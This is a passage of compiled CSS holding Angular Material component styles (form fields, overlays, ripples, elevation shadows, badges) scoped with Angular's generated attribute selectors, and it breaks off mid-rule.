    .mat-calendar-period-button[_ngcontent-ieb-c9] {
      font-size: 14px;
      font-weight: 500
    }

    .mat-calendar-table-header[_ngcontent-ieb-c9] th[_ngcontent-ieb-c9] {
      font-size: 11px;
      font-weight: 400
    }

    .mat-dialog-title[_ngcontent-ieb-c9] {
      font: 500 20px/32px Roboto, "Helvetica Neue", sans-serif
    }

    .mat-expansion-panel-header[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 15px;
      font-weight: 400
    }

    .mat-expansion-panel-content[_ngcontent-ieb-c9] {
      font: 400 14px/20px Roboto, "Helvetica Neue", sans-serif
    }

    .mat-form-field-wrapper[_ngcontent-ieb-c9] {
      padding-bottom: 1.34375em
    }

    .mat-form-field-prefix[_ngcontent-ieb-c9] .mat-icon[_ngcontent-ieb-c9],
    .mat-form-field-suffix[_ngcontent-ieb-c9] .mat-icon[_ngcontent-ieb-c9] {
      font-size: 150%;
      line-height: 1.125
    }

    .mat-form-field-prefix[_ngcontent-ieb-c9] .mat-icon-button[_ngcontent-ieb-c9],
    .mat-form-field-suffix[_ngcontent-ieb-c9] .mat-icon-button[_ngcontent-ieb-c9] {
      height: 1.5em;
      width: 1.5em
    }

    .mat-form-field-prefix[_ngcontent-ieb-c9] .mat-icon-button[_ngcontent-ieb-c9] .mat-icon[_ngcontent-ieb-c9],
    .mat-form-field-suffix[_ngcontent-ieb-c9] .mat-icon-button[_ngcontent-ieb-c9] .mat-icon[_ngcontent-ieb-c9] {
      height: 1.125em;
      line-height: 1.125
    }

    .mat-form-field-infix[_ngcontent-ieb-c9] {
      padding: .5em 0;
      border-top: .84375em solid transparent
    }

    .mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[_ngcontent-ieb-c9]:focus+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-form-field-can-float.mat-form-field-should-float[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.34375em) scale(.75);
      transform: translateY(-1.34375em) scale(.75);
      width: 133.33333333%
    }

    .mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[label][_ngcontent-ieb-c9]:not(:label-shown)+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.34374em) scale(.75);
      transform: translateY(-1.34374em) scale(.75);
      width: 133.33334333%
    }

    .mat-form-field-label-wrapper[_ngcontent-ieb-c9] {
      top: -.84375em;
      padding-top: .84375em
    }

    .mat-form-field-label[_ngcontent-ieb-c9] {
      top: 1.34375em
    }

    .mat-form-field-underline[_ngcontent-ieb-c9] {
      bottom: 1.34375em
    }

    .mat-form-field-subscript-wrapper[_ngcontent-ieb-c9] {
      font-size: 75%;
      margin-top: .66666667em;
      top: calc(100% - 1.79166667em)
    }

    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-form-field-wrapper[_ngcontent-ieb-c9] {
      padding-bottom: 1.25em
    }

    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-form-field-infix[_ngcontent-ieb-c9] {
      padding: .4375em 0
    }

    .mat-form-field-appearance-legacy.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[_ngcontent-ieb-c9]:focus+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-form-field-appearance-legacy.mat-form-field-can-float.mat-form-field-should-float[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.001px);
      transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.001px);
      -ms-transform: translateY(-1.28125em) scale(.75);
      width: 133.33333333%
    }

    .mat-form-field-appearance-legacy.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-form-field-autofill-control[_ngcontent-ieb-c9]:-webkit-autofill+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00101px);
      transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00101px);
      -ms-transform: translateY(-1.28124em) scale(.75);
      width: 133.33334333%
    }

    .mat-form-field-appearance-legacy.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[label][_ngcontent-ieb-c9]:not(:label-shown)+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00102px);
      transform: translateY(-1.28125em) scale(.75) perspective(100px) translateZ(.00102px);
      -ms-transform: translateY(-1.28123em) scale(.75);
      width: 133.33335333%
    }

    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      top: 1.28125em
    }

    .mat-form-field-appearance-legacy[_ngcontent-ieb-c9] .mat-form-field-subscript-wrapper[_ngcontent-ieb-c9] {
      margin-top: .54166667em;
      top: calc(100% - 1.66666667em)
    }

    @media print {

      .mat-form-field-appearance-legacy.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[_ngcontent-ieb-c9]:focus+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
      .mat-form-field-appearance-legacy.mat-form-field-can-float.mat-form-field-should-float[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
        -webkit-transform: translateY(-1.28122em) scale(.75);
        transform: translateY(-1.28122em) scale(.75)
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-form-field-autofill-control[_ngcontent-ieb-c9]:-webkit-autofill+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
        -webkit-transform: translateY(-1.28121em) scale(.75);
        transform: translateY(-1.28121em) scale(.75)
      }

      .mat-form-field-appearance-legacy.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[label][_ngcontent-ieb-c9]:not(:label-shown)+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
        -webkit-transform: translateY(-1.2812em) scale(.75);
        transform: translateY(-1.2812em) scale(.75)
      }
    }

    .mat-form-field-appearance-fill[_ngcontent-ieb-c9] .mat-form-field-infix[_ngcontent-ieb-c9] {
      padding: .25em 0 .75em
    }

    .mat-form-field-appearance-fill[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      top: 1.09375em;
      margin-top: -.5em
    }

    .mat-form-field-appearance-fill.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[_ngcontent-ieb-c9]:focus+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-form-field-appearance-fill.mat-form-field-can-float.mat-form-field-should-float[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-.59375em) scale(.75);
      transform: translateY(-.59375em) scale(.75);
      width: 133.33333333%
    }

    .mat-form-field-appearance-fill.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[label][_ngcontent-ieb-c9]:not(:label-shown)+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-.59374em) scale(.75);
      transform: translateY(-.59374em) scale(.75);
      width: 133.33334333%
    }

    .mat-form-field-appearance-outline[_ngcontent-ieb-c9] .mat-form-field-infix[_ngcontent-ieb-c9] {
      padding: 1em 0
    }

    .mat-form-field-appearance-outline[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      top: 1.84375em;
      margin-top: -.25em
    }

    .mat-form-field-appearance-outline.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[_ngcontent-ieb-c9]:focus+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9],
    .mat-form-field-appearance-outline.mat-form-field-can-float.mat-form-field-should-float[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.59375em) scale(.75);
      transform: translateY(-1.59375em) scale(.75);
      width: 133.33333333%
    }

    .mat-form-field-appearance-outline.mat-form-field-can-float[_ngcontent-ieb-c9] .mat-input-server[label][_ngcontent-ieb-c9]:not(:label-shown)+.mat-form-field-label-wrapper[_ngcontent-ieb-c9] .mat-form-field-label[_ngcontent-ieb-c9] {
      -webkit-transform: translateY(-1.59374em) scale(.75);
      transform: translateY(-1.59374em) scale(.75);
      width: 133.33334333%
    }

    .mat-grid-tile-footer[_ngcontent-ieb-c9],
    .mat-grid-tile-header[_ngcontent-ieb-c9] {
      font-size: 14px
    }

    .mat-grid-tile-footer[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9],
    .mat-grid-tile-header[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9] {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-grid-tile-footer[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9]:nth-child(n+2),
    .mat-grid-tile-header[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9]:nth-child(n+2) {
      font-size: 12px
    }

    input.mat-input-element[_ngcontent-ieb-c9] {
      margin-top: -.0625em
    }

    .mat-menu-item[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 14px;
      font-weight: 400
    }

    .mat-paginator[_ngcontent-ieb-c9],
    .mat-paginator-page-size[_ngcontent-ieb-c9] .mat-select-trigger[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 12px
    }

    .mat-radio-button[_ngcontent-ieb-c9],
    .mat-select[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-select-trigger[_ngcontent-ieb-c9] {
      height: 1.125em
    }

    .mat-slide-toggle-content[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-slider-thumb-label-text[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 12px;
      font-weight: 500
    }

    .mat-stepper-horizontal[_ngcontent-ieb-c9],
    .mat-stepper-vertical[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-step-label[_ngcontent-ieb-c9] {
      font-size: 14px;
      font-weight: 400
    }

    .mat-step-sub-label-error[_ngcontent-ieb-c9] {
      font-weight: 400
    }

    .mat-step-label-error[_ngcontent-ieb-c9] {
      font-size: 14px
    }

    .mat-step-label-selected[_ngcontent-ieb-c9] {
      font-size: 14px;
      font-weight: 500
    }

    .mat-tab-group[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-tab-label[_ngcontent-ieb-c9],
    .mat-tab-link[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 14px;
      font-weight: 500
    }

    .mat-toolbar[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] h1[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] h2[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] h3[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] h4[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] h5[_ngcontent-ieb-c9],
    .mat-toolbar[_ngcontent-ieb-c9] h6[_ngcontent-ieb-c9] {
      font: 500 20px/32px Roboto, "Helvetica Neue", sans-serif;
      margin: 0
    }

    .mat-tooltip[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 10px;
      padding-top: 6px;
      padding-bottom: 6px
    }

    .mat-tooltip-handset[_ngcontent-ieb-c9] {
      font-size: 14px;
      padding-top: 8px;
      padding-bottom: 8px
    }

    .mat-list-item[_ngcontent-ieb-c9],
    .mat-list-option[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9] {
      font-size: 16px
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9] {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9]:nth-child(n+2) {
      font-size: 14px
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] {
      font-size: 16px
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9] {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base[_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9]:nth-child(n+2) {
      font-size: 14px
    }

    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9] {
      font-size: 12px
    }

    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9] {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-list-item[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9]:nth-child(n+2),
    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] {
      font-size: 12px
    }

    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9] {
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      display: block;
      box-sizing: border-box
    }

    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-list-option[_ngcontent-ieb-c9] .mat-line[_ngcontent-ieb-c9]:nth-child(n+2) {
      font-size: 12px
    }

    .mat-list-base[dense][_ngcontent-ieb-c9] .mat-subheader[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 12px;
      font-weight: 500
    }

    .mat-option[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 16px;
      color: rgba(0, 0, 0, .87)
    }

    .mat-optgroup-label[_ngcontent-ieb-c9] {
      font: 500 14px/24px Roboto, "Helvetica Neue", sans-serif;
      color: rgba(0, 0, 0, .54)
    }

    .mat-simple-snackbar[_ngcontent-ieb-c9] {
      font-family: Roboto, "Helvetica Neue", sans-serif;
      font-size: 14px
    }

    .mat-simple-snackbar-action[_ngcontent-ieb-c9] {
      line-height: 1;
      font-family: inherit;
      font-size: inherit;
      font-weight: 500
    }

    .mat-ripple[_ngcontent-ieb-c9] {
      overflow: hidden;
      position: relative
    }

    .mat-ripple.mat-ripple-unbounded[_ngcontent-ieb-c9] {
      overflow: visible
    }

    .mat-ripple-element[_ngcontent-ieb-c9] {
      position: absolute;
      border-radius: 50%;
      pointer-events: none;
      transition: opacity, -webkit-transform 0s cubic-bezier(0, 0, .2, 1);
      transition: opacity, transform 0s cubic-bezier(0, 0, .2, 1);
      transition: opacity, transform 0s cubic-bezier(0, 0, .2, 1), -webkit-transform 0s cubic-bezier(0, 0, .2, 1);
      -webkit-transform: scale(0);
      transform: scale(0)
    }

    @media (-ms-high-contrast:active) {
      .mat-ripple-element[_ngcontent-ieb-c9] {
        display: none
      }
    }

    .cdk-visually-hidden[_ngcontent-ieb-c9] {
      border: 0;
      clip: rect(0 0 0 0);
      height: 1px;
      margin: -1px;
      overflow: hidden;
      padding: 0;
      position: absolute;
      width: 1px;
      outline: 0;
      -webkit-appearance: none;
      -moz-appearance: none
    }

    .cdk-global-overlay-wrapper[_ngcontent-ieb-c9],
    .cdk-overlay-container[_ngcontent-ieb-c9] {
      pointer-events: none;
      top: 0;
      left: 0;
      height: 100%;
      width: 100%
    }

    .cdk-overlay-container[_ngcontent-ieb-c9] {
      position: fixed;
      z-index: 1000
    }

    .cdk-overlay-container[_ngcontent-ieb-c9]:empty {
      display: none
    }

    .cdk-global-overlay-wrapper[_ngcontent-ieb-c9] {
      display: flex;
      position: absolute;
      z-index: 1000
    }

    .cdk-overlay-pane[_ngcontent-ieb-c9] {
      position: absolute;
      pointer-events: auto;
      box-sizing: border-box;
      z-index: 1000;
      display: flex;
      max-width: 100%;
      max-height: 100%
    }

    .cdk-overlay-backdrop[_ngcontent-ieb-c9] {
      position: absolute;
      top: 0;
      bottom: 0;
      left: 0;
      right: 0;
      z-index: 1000;
      pointer-events: auto;
      -webkit-tap-highlight-color: transparent;
      transition: opacity .4s cubic-bezier(.25, .8, .25, 1);
      opacity: 0
    }

    .cdk-overlay-backdrop.cdk-overlay-backdrop-showing[_ngcontent-ieb-c9] {
      opacity: 1
    }

    @media screen and (-ms-high-contrast:active) {
      .cdk-overlay-backdrop.cdk-overlay-backdrop-showing[_ngcontent-ieb-c9] {
        opacity: .6
      }
    }

    .cdk-overlay-dark-backdrop[_ngcontent-ieb-c9] {
      background: rgba(0, 0, 0, .32)
    }

    .cdk-overlay-transparent-backdrop[_ngcontent-ieb-c9],
    .cdk-overlay-transparent-backdrop.cdk-overlay-backdrop-showing[_ngcontent-ieb-c9] {
      opacity: 0
    }

    .cdk-overlay-connected-position-bounding-box[_ngcontent-ieb-c9] {
      position: absolute;
      z-index: 1000;
      display: flex;
      flex-direction: column;
      min-width: 1px;
      min-height: 1px
    }

    .cdk-global-scrollblock[_ngcontent-ieb-c9] {
      position: fixed;
      width: 100%;
      overflow-y: scroll
    }

    @-webkit-keyframes cdk-text-field-autofill-start {}

    @keyframes cdk-text-field-autofill-start {}

    @-webkit-keyframes cdk-text-field-autofill-end {}

    @keyframes cdk-text-field-autofill-end {}

    .cdk-text-field-autofill-monitored[_ngcontent-ieb-c9]:-webkit-autofill {
      -webkit-animation-name: cdk-text-field-autofill-start;
      animation-name: cdk-text-field-autofill-start
    }

    .cdk-text-field-autofill-monitored[_ngcontent-ieb-c9]:not(:-webkit-autofill) {
      -webkit-animation-name: cdk-text-field-autofill-end;
      animation-name: cdk-text-field-autofill-end
    }

    textarea.cdk-textarea-autosize[_ngcontent-ieb-c9] {
      resize: none
    }

    textarea.cdk-textarea-autosize-measuring[_ngcontent-ieb-c9] {
      height: auto !important;
      overflow: hidden !important;
      padding: 2px 0 !important;
      box-sizing: content-box !important
    }

    .mat-ripple-element[_ngcontent-ieb-c9] {
      background-color: rgba(0, 0, 0, .1)
    }

    .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-option-multiple):not(.mat-option-disabled),
    .mat-option[_ngcontent-ieb-c9]:focus:not(.mat-option-disabled),
    .mat-option[_ngcontent-ieb-c9]:hover:not(.mat-option-disabled) {
      background: rgba(0, 0, 0, .04)
    }

    .mat-option.mat-active[_ngcontent-ieb-c9] {
      background: rgba(0, 0, 0, .04);
      color: rgba(0, 0, 0, .87)
    }

    .mat-option.mat-option-disabled[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-primary[_ngcontent-ieb-c9] .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-option-disabled) {
      color: #009688
    }

    .mat-accent[_ngcontent-ieb-c9] .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-option-disabled) {
      color: #2196f3
    }

    .mat-warn[_ngcontent-ieb-c9] .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-option-disabled) {
      color: #f44336
    }

    .mat-optgroup-disabled[_ngcontent-ieb-c9] .mat-optgroup-label[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .38)
    }

    .mat-pseudo-checkbox[_ngcontent-ieb-c9] {
      color: rgba(0, 0, 0, .54)
    }

    .mat-pseudo-checkbox[_ngcontent-ieb-c9]::after {
      color: #fafafa
    }

    .mat-pseudo-checkbox-disabled[_ngcontent-ieb-c9] {
      color: #b0b0b0
    }

    .mat-accent[_ngcontent-ieb-c9] .mat-pseudo-checkbox-checked[_ngcontent-ieb-c9],
    .mat-accent[_ngcontent-ieb-c9] .mat-pseudo-checkbox-indeterminate[_ngcontent-ieb-c9],
    .mat-pseudo-checkbox-checked[_ngcontent-ieb-c9],
    .mat-pseudo-checkbox-indeterminate[_ngcontent-ieb-c9] {
      background: #2196f3
    }

    .mat-primary[_ngcontent-ieb-c9] .mat-pseudo-checkbox-checked[_ngcontent-ieb-c9],
    .mat-primary[_ngcontent-ieb-c9] .mat-pseudo-checkbox-indeterminate[_ngcontent-ieb-c9] {
      background: #009688
    }

    .mat-warn[_ngcontent-ieb-c9] .mat-pseudo-checkbox-checked[_ngcontent-ieb-c9],
    .mat-warn[_ngcontent-ieb-c9] .mat-pseudo-checkbox-indeterminate[_ngcontent-ieb-c9] {
      background: #f44336
    }

    .mat-pseudo-checkbox-checked.mat-pseudo-checkbox-disabled[_ngcontent-ieb-c9],
    .mat-pseudo-checkbox-indeterminate.mat-pseudo-checkbox-disabled[_ngcontent-ieb-c9] {
      background: #b0b0b0
    }

    .mat-elevation-z0[_ngcontent-ieb-c9] {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z1[_ngcontent-ieb-c9] {
      box-shadow: 0 2px 1px -1px rgba(0, 0, 0, .2), 0 1px 1px 0 rgba(0, 0, 0, .14), 0 1px 3px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z2[_ngcontent-ieb-c9] {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z3[_ngcontent-ieb-c9] {
      box-shadow: 0 3px 3px -2px rgba(0, 0, 0, .2), 0 3px 4px 0 rgba(0, 0, 0, .14), 0 1px 8px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z4[_ngcontent-ieb-c9] {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z5[_ngcontent-ieb-c9] {
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 5px 8px 0 rgba(0, 0, 0, .14), 0 1px 14px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z6[_ngcontent-ieb-c9] {
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 6px 10px 0 rgba(0, 0, 0, .14), 0 1px 18px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z7[_ngcontent-ieb-c9] {
      box-shadow: 0 4px 5px -2px rgba(0, 0, 0, .2), 0 7px 10px 1px rgba(0, 0, 0, .14), 0 2px 16px 1px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z8[_ngcontent-ieb-c9] {
      box-shadow: 0 5px 5px -3px rgba(0, 0, 0, .2), 0 8px 10px 1px rgba(0, 0, 0, .14), 0 3px 14px 2px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z9[_ngcontent-ieb-c9] {
      box-shadow: 0 5px 6px -3px rgba(0, 0, 0, .2), 0 9px 12px 1px rgba(0, 0, 0, .14), 0 3px 16px 2px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z10[_ngcontent-ieb-c9] {
      box-shadow: 0 6px 6px -3px rgba(0, 0, 0, .2), 0 10px 14px 1px rgba(0, 0, 0, .14), 0 4px 18px 3px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z11[_ngcontent-ieb-c9] {
      box-shadow: 0 6px 7px -4px rgba(0, 0, 0, .2), 0 11px 15px 1px rgba(0, 0, 0, .14), 0 4px 20px 3px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z12[_ngcontent-ieb-c9] {
      box-shadow: 0 7px 8px -4px rgba(0, 0, 0, .2), 0 12px 17px 2px rgba(0, 0, 0, .14), 0 5px 22px 4px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z13[_ngcontent-ieb-c9] {
      box-shadow: 0 7px 8px -4px rgba(0, 0, 0, .2), 0 13px 19px 2px rgba(0, 0, 0, .14), 0 5px 24px 4px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z14[_ngcontent-ieb-c9] {
      box-shadow: 0 7px 9px -4px rgba(0, 0, 0, .2), 0 14px 21px 2px rgba(0, 0, 0, .14), 0 5px 26px 4px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z15[_ngcontent-ieb-c9] {
      box-shadow: 0 8px 9px -5px rgba(0, 0, 0, .2), 0 15px 22px 2px rgba(0, 0, 0, .14), 0 6px 28px 5px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z16[_ngcontent-ieb-c9] {
      box-shadow: 0 8px 10px -5px rgba(0, 0, 0, .2), 0 16px 24px 2px rgba(0, 0, 0, .14), 0 6px 30px 5px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z17[_ngcontent-ieb-c9] {
      box-shadow: 0 8px 11px -5px rgba(0, 0, 0, .2), 0 17px 26px 2px rgba(0, 0, 0, .14), 0 6px 32px 5px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z18[_ngcontent-ieb-c9] {
      box-shadow: 0 9px 11px -5px rgba(0, 0, 0, .2), 0 18px 28px 2px rgba(0, 0, 0, .14), 0 7px 34px 6px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z19[_ngcontent-ieb-c9] {
      box-shadow: 0 9px 12px -6px rgba(0, 0, 0, .2), 0 19px 29px 2px rgba(0, 0, 0, .14), 0 7px 36px 6px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z20[_ngcontent-ieb-c9] {
      box-shadow: 0 10px 13px -6px rgba(0, 0, 0, .2), 0 20px 31px 3px rgba(0, 0, 0, .14), 0 8px 38px 7px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z21[_ngcontent-ieb-c9] {
      box-shadow: 0 10px 13px -6px rgba(0, 0, 0, .2), 0 21px 33px 3px rgba(0, 0, 0, .14), 0 8px 40px 7px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z22[_ngcontent-ieb-c9] {
      box-shadow: 0 10px 14px -6px rgba(0, 0, 0, .2), 0 22px 35px 3px rgba(0, 0, 0, .14), 0 8px 42px 7px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z23[_ngcontent-ieb-c9] {
      box-shadow: 0 11px 14px -7px rgba(0, 0, 0, .2), 0 23px 36px 3px rgba(0, 0, 0, .14), 0 9px 44px 8px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z24[_ngcontent-ieb-c9] {
      box-shadow: 0 11px 15px -7px rgba(0, 0, 0, .2), 0 24px 38px 3px rgba(0, 0, 0, .14), 0 9px 46px 8px rgba(0, 0, 0, .12)
    }

    .mat-app-background[_ngcontent-ieb-c9] {
      background-color: #fafafa;
      color: rgba(0, 0, 0, .87)
    }

    .mat-theme-loaded-marker[_ngcontent-ieb-c9] {
      display: none
    }

    .mat-autocomplete-panel[_ngcontent-ieb-c9] {
      background: #fff;
      color: rgba(0, 0, 0, .87)
    }

    .mat-autocomplete-panel[_ngcontent-ieb-c9]:not([class*=mat-elevation-z]) {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-autocomplete-panel[_ngcontent-ieb-c9] .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-active):not(:hover) {
      background: #fff
    }

    .mat-autocomplete-panel[_ngcontent-ieb-c9] .mat-option.mat-selected[_ngcontent-ieb-c9]:not(.mat-active):not(:hover):not(.mat-option-disabled) {
      color: rgba(0, 0, 0, .87)
    }

    @media (-ms-high-contrast:active) {
      .mat-badge-content[_ngcontent-ieb-c9] {
        outline: solid 1px;
        border-radius: 0
      }

      .mat-checkbox-disabled[_ngcontent-ieb-c9] {
        opacity: .5
      }
    }

    .mat-badge-accent[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      background: #2196f3;
      color: #fff
    }

    .mat-badge-warn[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      color: #fff;
      background: #f44336
    }

    .mat-badge[_ngcontent-ieb-c9] {
      position: relative
    }

    .mat-badge-hidden[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      display: none
    }

    .mat-badge-disabled[_ngcontent-ieb-c9] .mat-badge-content[_ngcontent-ieb-c9] {
      background: #b9b9b9;
      color: rgba(0, 0, 0, .38)
    }

    .mat-badge-content[_ngcontent-ieb-c9] {
      color: #fff;
      background: #009688;
      position: absolute;
      text-align: center;
      display: inline-block;
      border-radius: 50%;
      transition: -webkit-transform .2s ease-in-out;
      transition: transform .2s ease-in-out;
      transition: transform .2s ease-in-out, -webkit-transform .2s ease-in-out;
      -webkit-transform: scale(.6);
      transform: scale(.6);
      overflow: hidden;
      white-space: nowrap;
